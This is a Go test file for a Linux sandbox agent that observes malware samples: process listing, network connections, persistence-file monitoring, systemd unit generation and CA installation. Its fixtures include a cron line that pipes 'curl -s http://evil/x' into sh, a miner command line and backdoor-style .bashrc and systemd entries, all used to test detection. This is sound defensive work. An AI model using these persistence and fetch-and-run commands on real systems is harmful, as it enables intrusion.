//go:build !windows

// The Linux guest's observers (procfs, persistence files, Firefox policy)
// build everywhere, but these tests assert Linux paths ("/etc/..."), which
// filepath renders with backslashes on Windows: run on the Windows guest's
// test binary (#37's AWS run) they failed before any change. Not Windows.
package agent

import (
	"encoding/json"
	"encoding/pem"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
)

// comm can contain spaces and ")" (a process may name itself anything), so a
// naive split on the first ")" reads the wrong field as the parent PID.
func TestStatParserSurvivesParenthesesInProcessName(t *testing.T) {
	comm, ppid, ok := parseStat([]byte("4242 (evil) (x y) S 77 4242 4242 0 -1 ..."))
	if !ok || comm != "evil) (x y" || ppid != 77 {
		t.Fatalf("got %q %d %v", comm, ppid, ok)
	}
	if _, _, ok := parseStat([]byte("garbage")); ok {
		t.Fatal("accepted garbage")
	}
}

// A sample that deletes its own file keeps running; the table must still name
// it by its exe and keep the "(deleted)" marker in the path.
func TestProcfsNamesFromExeAndKeepsDeletedMarker(t *testing.T) {
	root := t.TempDir()
	mk := func(pid, stat, exe, cmd string) {
		d := filepath.Join(root, pid)
		os.MkdirAll(d, 0o755)
		os.WriteFile(filepath.Join(d, "stat"), []byte(stat), 0o644)
		os.WriteFile(filepath.Join(d, "cmdline"), []byte(cmd), 0o644)
		if exe != "" {
			os.Symlink(exe, filepath.Join(d, "exe"))
		}
	}
	mk("1", "1 (systemd) S 0 1 1", "/usr/lib/systemd/systemd", "/sbin/init\x00splash\x00")
	mk("2", "2 (kthreadd) S 0 0 0", "", "")
	mk("900", "900 (kworker/0:1-events) I 2 0 0", "", "")
	mk("901", "901 (init.sh) S 1 0 0", "", "")
	mk("4242", "4242 (x) S 1 4242 4242", "/tmp/.hidden/miner (deleted)", "./miner\x00--pool\x00evil:3333\x00")
	os.MkdirAll(filepath.Join(root, "self"), 0o755) // not a PID: skipped

	ps, err := readProcs(root)
	if err != nil {
		t.Fatal(err)
	}
	got := map[uint32]Proc{}
	for _, p := range ps {
		got[p.PID] = p
	}
	if len(got) != 3 {
		t.Fatalf("want 3 processes, got %+v", ps)
	}
	if m := got[4242]; m.Name != "miner" || m.Path != "/tmp/.hidden/miner (deleted)" || m.Cmdline != "./miner --pool evil:3333" || m.PPID != 1 {
		t.Errorf("sample row: %+v", m)
	}
	if _, ok := got[900]; ok {
		t.Error("kernel worker listed: its renames would flood the feed")
	}
	if _, ok := got[2]; ok {
		t.Error("kthreadd listed")
	}
	if u := got[901]; u.Name != "init.sh" || u.Path != "" { // no exe link: falls back to comm
		t.Errorf("exe-less row: %+v", u)
	}
}

// The live table on this machine must contain this test process with its real
// parent, name and command line.
func TestLiveProcfsSeesThisProcess(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("needs /proc")
	}
	ps, err := readProcs("/proc")
	if err != nil {
		t.Fatal(err)
	}
	for _, p := range ps {
		if p.PID == uint32(os.Getpid()) {
			if p.PPID != uint32(os.Getppid()) || !strings.HasSuffix(os.Args[0], p.Name) || !strings.Contains(p.Cmdline, "-test.") {
				t.Fatalf("self row wrong: %+v (args %v)", p, os.Args)
			}
			return
		}
	}
	t.Fatal("own PID missing from /proc table")
}

// A connection this process opens must show up owned by this PID, in the
// Windows state vocabulary the host displays.
func TestLiveLinuxTCPTableShowsOwnConnection(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("needs /proc/net/tcp")
	}
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	c, err := net.Dial("tcp", ln.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	port := uint16(ln.Addr().(*net.TCPAddr).Port)
	conns, err := gopsutilNet{}.Conns()
	if err != nil {
		t.Fatal(err)
	}
	for _, x := range conns {
		if x.RemotePort == port && x.PID == uint32(os.Getpid()) {
			if x.State != "Established" {
				t.Fatalf("state %q, want Established", x.State)
			}
			return
		}
	}
	t.Fatalf("own connection to :%d not found among %d rows", port, len(conns))
}

// Persistence: a cron drop, a new systemd unit enabled through a .wants
// symlink, and an edited .bashrc must each be reported once, after a silent
// baseline, in the RegValue shape the host turns into cards.
func TestPersistenceFilesAreReportedWhenWrittenOrChanged(t *testing.T) {
	root := t.TempDir()
	w := func(rel, s string) {
		p := filepath.Join(root, rel)
		os.MkdirAll(filepath.Dir(p), 0o755)
		if err := os.WriteFile(p, []byte(s), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	w("etc/crontab", "SHELL=/bin/sh\n")
	w("home/alice/.bashrc", "alias ll='ls -l'\n")
	w("etc/unrelated.conf", "x=1\n")
	src := persistSource{root}
	var d regDiff
	vals, _ := src.Values()
	if ev := d.New(vals); ev != nil {
		t.Fatalf("baseline reported %v", ev)
	}

	w("etc/cron.d/updater", "* * * * * root curl -s http://evil/x | sh\n")
	w("etc/systemd/system/sshd-helper.service", "[Service]\nExecStart=/tmp/x\n")
	os.MkdirAll(filepath.Join(root, "etc/systemd/system/multi-user.target.wants"), 0o755)
	os.Symlink("/etc/systemd/system/sshd-helper.service", filepath.Join(root, "etc/systemd/system/multi-user.target.wants/sshd-helper.service"))
	w("home/alice/.bashrc", "alias ll='ls -l'\n/tmp/.x &\n")
	w("etc/unrelated.conf", "x=2\n") // not a persistence location

	vals, _ = src.Values()
	got := map[string]string{}
	for _, e := range d.New(vals) {
		got[e.PSPath+e.Name] = e.Value
	}
	want := map[string]string{
		"/etc/cron.d/updater":                                             "* * * * * root curl -s http://evil/x | sh\n",
		"/etc/systemd/system/sshd-helper.service":                         "[Service]\nExecStart=/tmp/x\n",
		"/etc/systemd/system/multi-user.target.wants/sshd-helper.service": "-> /etc/systemd/system/sshd-helper.service",
		"/home/alice/.bashrc":                                             "alias ll='ls -l'\n/tmp/.x &\n",
	}
	if len(got) != len(want) {
		t.Fatalf("got %d events %v, want %d", len(got), got, len(want))
	}
	for k, v := range want {
		if got[k] != v {
			t.Errorf("%s = %q, want %q", k, got[k], v)
		}
	}
}

// A change past the shown excerpt (or in a binary file) must still re-report:
// the value carries a content hash whenever it does not carry the content.
func TestPersistenceChangeBeyondExcerptIsStillReported(t *testing.T) {
	root := t.TempDir()
	p := filepath.Join(root, "etc", "profile")
	os.MkdirAll(filepath.Dir(p), 0o755)
	long := strings.Repeat("# comment\n", 500)
	os.WriteFile(p, []byte(long+"a\n"), 0o644)
	v1, _ := describeFile(p)
	os.WriteFile(p, []byte(long+"b\n"), 0o644)
	v2, _ := describeFile(p)
	if v1 == v2 || !strings.Contains(v2, "sha256") || len(v2) > persistShow+80 {
		t.Fatalf("tail change not visible: %q vs %q", v1[len(v1)-60:], v2[len(v2)-60:])
	}
	os.WriteFile(p, []byte("\x7fELF\x00\x01"), 0o644)
	if v, _ := describeFile(p); !strings.HasPrefix(v, "binary (6 bytes, sha256 ") {
		t.Fatalf("binary value %q", v)
	}
}

// The home path is user input landing in ExecStart: spaces, quotes and "%"
// (a systemd specifier) must survive as one literal argument.
func TestUnitFileQuotesHomeForSystemd(t *testing.T) {
	u := unitFile("/usr/local/bin/cherry-agent", "192.168.222.1", `/home/a b/"q"%h`, ServiceOptions{})
	want := `ExecStart="/usr/local/bin/cherry-agent" "run" "-host" "192.168.222.1" "-home" "/home/a b/\"q\"%%h"`
	if !strings.Contains(u, want+"\n") || !strings.Contains(u, "Restart=always") || !strings.Contains(u, "WantedBy=multi-user.target") {
		t.Fatalf("unit:\n%s", u)
	}
	if out, err := exec.Command("systemd-analyze", "--help").CombinedOutput(); err == nil && len(out) > 0 {
		// Verify the syntax against a binary that exists here (it checks that too).
		bin, _ := exec.LookPath("true")
		f := filepath.Join(t.TempDir(), "cherry-agent.service")
		os.WriteFile(f, []byte(unitFile(bin, "192.168.222.1", `/home/a b/"q"%h`, ServiceOptions{ScreenPasswordFile: "/etc/cherry/vnc password"})), 0o644)
		if out, err := exec.Command("systemd-analyze", "verify", "--man=no", f).CombinedOutput(); err != nil && strings.Contains(string(out), "cherry-agent.service:") {
			t.Fatalf("systemd-analyze verify: %s", out)
		}
	}
}

// Debian puts the CA in ca-certificates as *.crt (other names are ignored);
// Fedora uses the p11-kit anchors directory. The right one must be picked by
// what exists on the guest.
func TestTrustStoreFollowsTheDistributionFamily(t *testing.T) {
	deb, rpm, none := t.TempDir(), t.TempDir(), t.TempDir()
	os.MkdirAll(filepath.Join(deb, "usr/local/share/ca-certificates"), 0o755)
	os.MkdirAll(filepath.Join(rpm, "etc/pki/ca-trust/source/anchors"), 0o755)
	if s, ok := pickTrustStore(deb); !ok || s.Update[0] != "update-ca-certificates" || !strings.HasSuffix(s.File, ".crt") {
		t.Errorf("deb: %+v %v", s, ok)
	}
	if s, ok := pickTrustStore(rpm); !ok || s.Update[0] != "update-ca-trust" {
		t.Errorf("rpm: %+v %v", s, ok)
	}
	if _, ok := pickTrustStore(none); ok {
		t.Error("picked a store on a system without one")
	}
	if b, _ := pem.Decode(derToPEM([]byte{1, 2, 3})); b == nil || b.Type != "CERTIFICATE" {
		t.Error("PEM encoding")
	}
}

// Linux tree roots: the user's systemd manager and console logins, never PID 1
// (that would make the whole OS "the session").
func TestLinuxTreeRootsAreTheUserSession(t *testing.T) {
	procs := []Proc{
		{PID: 1, Name: "systemd"},
		{PID: 50, PPID: 1, Name: "sshd"},
		{PID: 1000, PPID: 1, Name: "systemd"},
		{PID: 1100, PPID: 1000, Name: "gnome-terminal-server"},
		{PID: 1200, PPID: 1100, Name: "bash"},
		{PID: 1300, PPID: 1200, Name: "sample"},
		{PID: 700, PPID: 1, Name: "login"},
		{PID: 701, PPID: 700, Name: "bash"},
	}
	tree := buildTree(procs, linuxTreeRoot)
	if len(tree) != 2 || tree[0].PID != 1000 || tree[1].PID != 700 {
		t.Fatalf("roots: %+v", tree)
	}
	if tree[0].Childs[0].Childs[0].Childs[0].Name != "sample" {
		t.Fatalf("sample not under the session: %+v", tree[0])
	}
}

// Samples extracted as root must end up owned by the analyst and executable.
func TestHandOverGivesSamplesToHomeOwner(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("linux hand-over")
	}
	home := t.TempDir()
	dest := filepath.Join(home, "Desktop", "temp")
	os.MkdirAll(dest, 0o755)
	f := filepath.Join(dest, "sample.elf")
	os.WriteFile(f, []byte("\x7fELF"), 0o644)
	if err := handOver(dest); err != nil {
		t.Fatal(err)
	}
	fi, _ := os.Stat(f)
	if fi.Mode().Perm() != 0o755 {
		t.Fatalf("mode %v, want 0755", fi.Mode().Perm())
	}
}

// Firefox reads policies.json; the path it installs from must be the file the
// installer writes, or HTTPS in Firefox fails with certificate errors.
func TestFirefoxPolicyInstallsTheCAFileTheInstallerWrites(t *testing.T) {
	var p struct {
		Policies struct {
			Certificates struct{ Install []string }
		}
	}
	if err := json.Unmarshal(firefoxPolicy(), &p); err != nil {
		t.Fatal(err)
	}
	want := filepath.Join(firefoxPolicyDir, firefoxCAFile)
	if got := p.Policies.Certificates.Install; len(got) != 1 || got[0] != want {
		t.Fatalf("Install = %v, want [%s]", got, want)
	}
}
